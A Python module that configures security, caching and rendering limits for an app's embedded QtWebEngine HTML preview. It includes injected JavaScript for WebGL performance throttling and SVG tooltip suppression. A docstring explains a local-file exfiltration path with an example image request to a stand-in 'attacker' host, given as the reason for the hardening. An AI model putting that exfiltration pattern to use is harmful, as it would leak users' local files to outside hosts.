"""Preview permissions, rendering limits and WebEngine script setup."""



PREVIEW_HTTP_CACHE_MAX_BYTES = 128 * 1024 * 1024
PREVIEW_PERF_GUARD_NAME = "codepulse_preview_perf_guard"
PREVIEW_SVG_TITLE_SUPPRESSOR_NAME = "codepulse_preview_svg_title_suppressor"
PREVIEW_MAX_WEBGL_PIXELS = 850_000


def _web_attribute(settings_cls, name):
    """取 WebAttribute 枚举成员；Qt6 换过命名空间（类上 / 内嵌 WebAttribute）。"""
    enum = getattr(settings_cls, "WebAttribute", settings_cls)
    return getattr(enum, name, None)


def javascript_allowed_for(url) -> bool:
    """`file://` 页面不给脚本执行权；http 预览照常。

    抽成独立函数是为了让"哪类页面禁脚本"这件事能被直接断言，而不是埋在
    `load()` 的分支里。
    """
    try:
        return not url.isLocalFile()
    except AttributeError:
        return True


def page_security_policy(url) -> dict:
    """内嵌页面安全策略的唯一推导点：由 URL 推导 (javascript, local_files)。

    2026-12-10 之前的教训：策略散落在各加载入口（open_location / HtmlPreview
    open / reload / back / forward / 导航守卫）各自手写，`_GuardedWebPage.
    acceptNavigationRequest` 在每次主导航时又会用旧口径覆盖一遍，入口改对了
    也会被守卫改回去——本地页面图片/视频因此时好时坏。

    现在只有这一个函数决定"哪类页面拿到什么权限"，所有施加策略的调用点
    （含导航守卫、历史前进后退）一律经由 `apply_page_security_for_url` 从
    当前导航 URL 现算，谁也不能再各写一套：

    * `file://` —— 脚本关闭、本地子资源放行。外发链路的必要环节是脚本把
      本地内容拼进请求，脚本关掉后链路已断；此时放开 `LocalContentCanAccess
      FileUrls` 让静态 `<img>`/`<video>` 的相对路径图片和视频正常显示，
      否则本地页面只剩 HTML/CSS 空壳。远程子资源仍然关闭。
    * 其余（http/https 预览）—— 脚本开启、本地子资源关闭。页面资源由
      本机静态服务按正常网页提供，不需要也不应该访问 `file://`。
    """
    try:
        local = url.isLocalFile()
    except AttributeError:
        local = False
    if local:
        return {"javascript": False, "local_files": True}
    return {"javascript": True, "local_files": False}


def apply_page_security_for_url(page, url) -> None:
    """按当前导航 URL 施加安全策略——所有加载入口的统一入口。"""
    apply_page_security(page, **page_security_policy(url))


def apply_page_security(page, *, javascript=True, local_files=False):
    """收紧内嵌页面的本地内容权限（参数由 `page_security_policy` 推导）。

    QtWebEngine 的默认值是 `LocalContentCanAccessFileUrls=true`，也就是
    `file://` 页面可以用 XHR/fetch 读同一台机器上的其它本地文件；而
    `<img src="https://attacker/?d=…">` 这类子资源请求不受该开关限制，于是
    "读本地文件 → 拼进图片 URL"就是一条完整的外发路径。预览的 HTML 可能来自
    模型生成、也可能来自项目里下载的不可信文件，因此远程访问与开窗一律关掉：

    * `LocalContentCanAccessRemoteUrls=False` —— 本地页面不得跨到远程源
    * `JavascriptCanOpenWindows=False` —— 页面不能自开新窗口（`newWindowRequested`
      另有处理，这里是第二道）
    * `LocalContentCanAccessFileUrls` / `JavascriptEnabled` —— 按
      `page_security_policy` 的推导结果设置，不要在调用点手写。
    """
    try:
        from PySide6.QtWebEngineCore import QWebEngineSettings
    except ImportError:
        return
    settings = page.settings()
    for name, enabled in (
        ("LocalContentCanAccessFileUrls", bool(local_files)),
        ("LocalContentCanAccessRemoteUrls", False),
        ("JavascriptCanOpenWindows", False),
        ("JavascriptEnabled", bool(javascript)),
    ):
        attribute = _web_attribute(QWebEngineSettings, name)
        if attribute is not None:
            settings.setAttribute(attribute, enabled)


def configure_preview_page_settings(page):
    """Trim heavyweight browser features that embedded previews do not need."""
    if page is None:
        return
    try:
        from PySide6.QtWebEngineCore import QWebEngineSettings
    except ImportError:
        return
    settings = page.settings()
    for name in ("PluginsEnabled", "ScreenCaptureEnabled", "DnsPrefetchEnabled"):
        attribute = _web_attribute(QWebEngineSettings, name)
        if attribute is not None:
            settings.setAttribute(attribute, False)


def configure_preview_profile(profile):
    """Cap in-memory HTTP cache and avoid persisting preview session cookies."""
    if profile is None:
        return
    if hasattr(profile, "setHttpCacheMaximumSize"):
        profile.setHttpCacheMaximumSize(PREVIEW_HTTP_CACHE_MAX_BYTES)
    try:
        from PySide6.QtWebEngineCore import QWebEngineProfile
        policy = getattr(QWebEngineProfile, "PersistentCookiesPolicy", None)
        no_persist = getattr(policy, "NoPersistentCookies", None) if policy is not None else None
        if no_persist is not None and hasattr(profile, "setPersistentCookiesPolicy"):
            profile.setPersistentCookiesPolicy(no_persist)
    except ImportError:
        pass


def build_preview_perf_guard_source(*, max_pixels: int = PREVIEW_MAX_WEBGL_PIXELS,
                                    dpr_cap: float = 1.0,
                                    loopback_only: bool = False) -> str:
    """Build MainWorld script capping WebGL DPR/pixel budget & pausing hidden rAF loops.

    * `window.devicePixelRatio` is always kept >= 1.0 so Three.js `OrbitControls`
      `(window.devicePixelRatio | 0)` never truncates to 0 and divides by zero.
    * Native HTML/CSS text and UI HUDs keep full Chromium compositor HiDPI crispness
      while heavy WebGL canvases scale down within GPU fill-rate budget.
    """
    max_px = max(250_000, int(max_pixels))
    safe_dpr_cap = max(1.0, float(dpr_cap))
    scope_guard = (
        "const h = (location && location.hostname) || ''; "
        "if (h !== '127.0.0.1' && h !== 'localhost' && h !== '::1') return;"
        if loopback_only else
        "const p = (location && location.protocol) || ''; "
        "const h = (location && location.hostname) || ''; "
        "if (p !== 'file:' && h !== '127.0.0.1' && h !== 'localhost' && h !== '::1') return;"
    )
    return f"""
(() => {{
    if (window.__codepulsePerfGuard) return;
    {scope_guard}
    const MAX_PIXELS = {max_px};
    const DPR_CAP = {safe_dpr_cap:.3f};
    const MIN_SCALE = 0.72;
    const TARGET_FRAME_MS = 24.0;
    const SLOW_FRAME_MS = 28.0;
    const FAST_FRAME_MS = 14.5;

    const nativeDesc = Object.getOwnPropertyDescriptor(window, 'devicePixelRatio')
        || (window.Window && Object.getOwnPropertyDescriptor(window.Window.prototype, 'devicePixelRatio'));
    const getNativeDpr = nativeDesc && nativeDesc.get
        ? () => Math.max(1, Number(nativeDesc.get.call(window)) || 1)
        : () => 1;
    Object.defineProperty(window, 'devicePixelRatio', {{
        configurable: true,
        get() {{
            const nativeDpr = getNativeDpr();
            return Math.max(1, Math.min(nativeDpr, DPR_CAP));
        }},
    }});

    const origGetContext = HTMLCanvasElement.prototype.getContext;
    if (typeof origGetContext === 'function') {{
        HTMLCanvasElement.prototype.getContext = function(type, attrs) {{
            if (type === 'webgl' || type === 'webgl2' || type === 'experimental-webgl') {{
                const nextAttrs = attrs && typeof attrs === 'object'
                    ? (attrs.powerPreference ? attrs : Object.assign({{}}, attrs, {{ powerPreference: 'high-performance' }}))
                    : {{ powerPreference: 'high-performance' }};
                return origGetContext.call(this, type, nextAttrs);
            }}
            return origGetContext.call(this, type, attrs);
        }};
    }}

    let hostPaused = false;
    let rafLast = 0;
    let warmupFrames = 0;
    let emaMs = 16.7;
    let slowStreak = 0;
    let fastStreak = 0;
    let lastAdjustAt = 0;
    let currentScale = 1.0;
    let applyingResize = false;
    const deferredRaf = [];
    const origRaf = window.requestAnimationFrame ? window.requestAnimationFrame.bind(window) : null;
    const origCaf = window.cancelAnimationFrame ? window.cancelAnimationFrame.bind(window) : null;
    let nextVirtualId = 1;
    const virtualMap = new Map();

    function viewportArea() {{
        return Math.max(1, (window.innerWidth || 1) * (window.innerHeight || 1));
    }}

    function budgetScaleForArea(area) {{
        if (area <= MAX_PIXELS) return 1.0;
        const ratio = Math.sqrt(MAX_PIXELS / area);
        return Math.max(MIN_SCALE, Math.min(1.0, Math.round(ratio * 20) / 20));
    }}

    function applyRenderScale(nextScale) {{
        const clamped = Math.max(MIN_SCALE, Math.min(1.0, nextScale));
        if (Math.abs(clamped - currentScale) < 0.03) return;
        currentScale = clamped;
        window.__codepulseRenderScale = clamped;
        const cp = window.__cp;
        const w = Math.max(1, window.innerWidth || 1);
        const h = Math.max(1, window.innerHeight || 1);
        if (cp && cp.renderer && typeof cp.renderer.setPixelRatio === 'function') {{
            try {{
                cp.renderer.setPixelRatio(clamped);
                if (typeof cp.renderer.setSize === 'function') cp.renderer.setSize(w, h, false);
                if (cp.composer) {{
                    if (typeof cp.composer.setPixelRatio === 'function') cp.composer.setPixelRatio(clamped);
                    if (typeof cp.composer.setSize === 'function') cp.composer.setSize(w, h);
                }}
                if (cp.bloom && typeof cp.bloom.setSize === 'function') cp.bloom.setSize(w, h);
            }} catch (_err) {{}}
        }}
        try {{
            window.dispatchEvent(new CustomEvent('codepulse:perfscale', {{
                detail: {{ scale: clamped, dpr: window.devicePixelRatio, emaMs: Math.round(emaMs * 10) / 10, area: w * h }}
            }}));
        }} catch (_err) {{}}
        if (!applyingResize) {{
            applyingResize = true;
            try {{
                window.dispatchEvent(new Event('resize'));
            }} finally {{
                applyingResize = false;
            }}
        }}
    }}

    function evaluateFrameBudget(now, dt) {{
        if (!(dt > 0 && dt < 250)) return;
        warmupFrames += 1;
        if (warmupFrames <= 15) return;
        emaMs = emaMs * 0.85 + dt * 0.15;
        const area = viewportArea();
        const areaTarget = budgetScaleForArea(area);
        if (emaMs > SLOW_FRAME_MS) {{
            slowStreak += 1;
            fastStreak = 0;
        }} else if (emaMs < FAST_FRAME_MS) {{
            fastStreak += 1;
            slowStreak = 0;
        }} else {{
            slowStreak = Math.max(0, slowStreak - 1);
            fastStreak = 0;
        }}
        if (now - lastAdjustAt < 3000) return;
        if (slowStreak >= 36 || (area > MAX_PIXELS && emaMs > TARGET_FRAME_MS && currentScale > areaTarget)) {{
            const stepped = Math.max(MIN_SCALE, Math.min(areaTarget, currentScale - 0.12));
            if (stepped < currentScale - 0.03) {{
                lastAdjustAt = now;
                slowStreak = 0;
                applyRenderScale(stepped);
            }}
        }} else if (fastStreak >= 90 && currentScale < areaTarget) {{
            const recovered = Math.min(areaTarget, currentScale + 0.10);
            if (recovered > currentScale + 0.03) {{
                lastAdjustAt = now;
                fastStreak = 0;
                applyRenderScale(recovered);
            }}
        }}
    }}

    function flushDeferredRaf() {{
        if (!origRaf || hostPaused || document.hidden || deferredRaf.length === 0) return;
        const batch = deferredRaf.splice(0, deferredRaf.length);
        for (const entry of batch) {{
            if (!virtualMap.has(entry.vid)) continue;
            const realId = origRaf((ts) => {{
                virtualMap.delete(entry.vid);
                onAnimationFrame(entry.cb, ts);
            }});
            virtualMap.set(entry.vid, realId);
        }}
    }}

    function onAnimationFrame(cb, ts) {{
        if (hostPaused || document.hidden) {{
            const vid = nextVirtualId++;
            virtualMap.set(vid, 0);
            deferredRaf.push({{ vid, cb }});
            return;
        }}
        const now = typeof ts === 'number' ? ts : performance.now();
        if (rafLast > 0) {{
            evaluateFrameBudget(now, now - rafLast);
        }}
        rafLast = now;
        cb(ts);
    }}

    if (origRaf) {{
        window.requestAnimationFrame = function(cb) {{
            if (typeof cb !== 'function') return origRaf(cb);
            if (hostPaused || document.hidden) {{
                const vid = nextVirtualId++;
                virtualMap.set(vid, 0);
                deferredRaf.push({{ vid, cb }});
                return -vid;
            }}
            return origRaf((ts) => onAnimationFrame(cb, ts));
        }};
        if (origCaf) {{
            window.cancelAnimationFrame = function(id) {{
                if (typeof id === 'number' && id < 0) {{
                    const vid = -id;
                    const realId = virtualMap.get(vid);
                    virtualMap.delete(vid);
                    if (realId) origCaf(realId);
                    return;
                }}
                return origCaf(id);
            }};
        }}
    }}

    window.addEventListener('resize', () => {{
        if (applyingResize) return;
        const area = viewportArea();
        const cap = budgetScaleForArea(area);
        if (area <= MAX_PIXELS && currentScale < 1.0) {{
            lastAdjustAt = performance.now();
            applyRenderScale(1.0);
        }} else if (area > MAX_PIXELS * 1.15 && currentScale > cap && emaMs > SLOW_FRAME_MS) {{
            lastAdjustAt = performance.now();
            applyRenderScale(cap);
        }}
    }}, {{ passive: true }});

    document.addEventListener('visibilitychange', () => {{
        if (!document.hidden && !hostPaused) {{
            rafLast = 0;
            flushDeferredRaf();
        }}
    }});

    window.__codepulseSetHostPaused = function(paused) {{
        hostPaused = Boolean(paused);
        if (!hostPaused && !document.hidden) {{
            rafLast = 0;
            flushDeferredRaf();
        }}
    }};

    window.__codepulseRenderScale = 1.0;
    window.__codepulsePerfGuard = {{
        get nativeDpr() {{ return getNativeDpr(); }},
        get dprCap() {{ return DPR_CAP; }},
        get scale() {{ return currentScale; }},
        get emaMs() {{ return emaMs; }},
        get paused() {{ return hostPaused || document.hidden; }},
        budgetScaleForArea,
        setScale: applyRenderScale,
    }};
}})();
"""


def install_preview_perf_guard(profile, *, max_pixels: int = PREVIEW_MAX_WEBGL_PIXELS,
                               dpr_cap: float = 1.0, loopback_only: bool = False):
    """Install the preview performance & pixel-budget guard onto `profile` idempotently."""
    if profile is None:
        return False
    try:
        from PySide6.QtWebEngineCore import QWebEngineScript
    except ImportError:
        return False
    scripts = profile.scripts()
    for existing in scripts.find(PREVIEW_PERF_GUARD_NAME):
        scripts.remove(existing)
    script = QWebEngineScript()
    script.setName(PREVIEW_PERF_GUARD_NAME)
    script.setInjectionPoint(QWebEngineScript.InjectionPoint.DocumentCreation)
    script.setWorldId(QWebEngineScript.ScriptWorldId.MainWorld)
    script.setRunsOnSubFrames(True)
    script.setSourceCode(build_preview_perf_guard_source(
        max_pixels=max_pixels,
        dpr_cap=dpr_cap,
        loopback_only=loopback_only,
    ))
    scripts.insert(script)
    return True


SVG_TITLE_SUPPRESSOR_SOURCE = """
(() => {
    if (window.__codepulseSvgTitleClean) return;
    window.__codepulseSvgTitleClean = true;
    const stripTitle = (t) => {
        const host = t.closest ? t.closest('svg') : null;
        if (host && !host.hasAttribute('aria-label')
            && !host.getAttribute('aria-labelledby')) {
            const label = (t.textContent || '').trim();
            if (label) host.setAttribute('aria-label', label);
        }
        t.remove();
    };
    const clean = (root) => {
        if (!root) return;
        if (root.matches) {
            if (root.matches('svg title') || (root.matches('title') && root.closest && root.closest('svg'))) {
                stripTitle(root);
                return;
            }
            if (root.matches('svg') && root.querySelectorAll) {
                for (const t of root.querySelectorAll('title')) {
                    stripTitle(t);
                }
                return;
            }
        }
        if (root.querySelectorAll) {
            for (const t of root.querySelectorAll('svg title')) {
                stripTitle(t);
            }
        }
    };
    clean(document);
    // 页面脚本运行后才生成的 SVG（D3、模板渲染）同样要清；DocumentCreation
    // 时机挂观察器即可全覆盖。
    new MutationObserver((mutations) => {
        for (const m of mutations) {
            for (const n of m.addedNodes) {
                if (n.nodeType === 1) clean(n);
            }
        }
    }).observe(document.documentElement, {childList: true, subtree: true});
})();
"""


def install_svg_title_suppressor(page):
    """把「SVG <title> 不再弹原生提示」的脚本装到**预览页**上（幂等）。

    背景：模型生成的 SVG 场景常把整幅画的说明写成 `<svg>` 的 `<title>` 子元素。
    浏览器标准行为是把它当原生气泡展示——SVG 铺满整页时鼠标放到哪里都会弹出，
    且要停几秒才消失。根源在生成内容，预览层兜底保证已生成的旧产物也正常。

    做法不是单纯删掉：转成宿主 `<svg>` 的 `aria-label`（缺省时），屏幕阅读器
    仍能读到这幅画的描述，只是不再触发鼠标悬浮提示。

    装在 `page.scripts()` 而不是 profile 上：这个预览视图专用一份页面，别波及
    「浏览器」标签页里的外部网站——那里 SVG `<title>` 是合法行为。
    注意 `file://` 回退路线禁用脚本，注入不生效；那条路线只在静态服务起不来
    时出现，属退化体验。
    """
    if page is None:
        return False
    try:
        from PySide6.QtWebEngineCore import QWebEngineScript
    except ImportError:
        return False
    scripts = page.scripts()
    for existing in scripts.find(PREVIEW_SVG_TITLE_SUPPRESSOR_NAME):
        scripts.remove(existing)
    script = QWebEngineScript()
    script.setName(PREVIEW_SVG_TITLE_SUPPRESSOR_NAME)
    # DocumentReady（DOMContentLoaded）而不是 DocumentCreation：后者在 HTML 还没
    # 解析时就执行，querySelectorAll 抓不到任何元素、documentElement 也是 null。
    # 静态 SVG 在这一时机清掉；运行期才生成的 SVG 由 MutationObserver 兜住。
    script.setInjectionPoint(QWebEngineScript.InjectionPoint.DocumentReady)
    script.setWorldId(QWebEngineScript.ScriptWorldId.MainWorld)
    script.setRunsOnSubFrames(True)
    script.setSourceCode(SVG_TITLE_SUPPRESSOR_SOURCE)
    scripts.insert(script)
    return True
